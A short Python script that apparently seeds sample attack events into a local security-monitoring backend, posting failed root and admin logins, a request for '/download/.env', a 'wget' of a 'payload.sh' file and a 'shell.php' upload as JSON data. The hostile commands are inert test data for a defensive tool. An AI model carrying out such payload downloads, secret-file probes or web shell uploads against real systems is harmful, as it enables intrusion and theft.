import os, requests
BASE=os.getenv("BACKEND_URL","http://localhost:8000"); KEY=os.getenv("ACIS_API_KEY","dev-acis-key")
events=[("login_failed",{"username":"root"}), ("login_failed",{"username":"admin"}), ("http_request",{"path":"/download/.env"}), ("command",{"command":"wget http://local.test/payload.sh"}), ("file_upload",{"filename":"shell.php"})]
for t,n in events:
    print(requests.post(f"{BASE}/api/events",headers={"X-ACIS-Key":KEY},json={"source_system":"seed","event_type":t,"attacker_ip":"203.0.113.10","session_id":"seed-demo","normalized":n,"raw":n}).status_code)
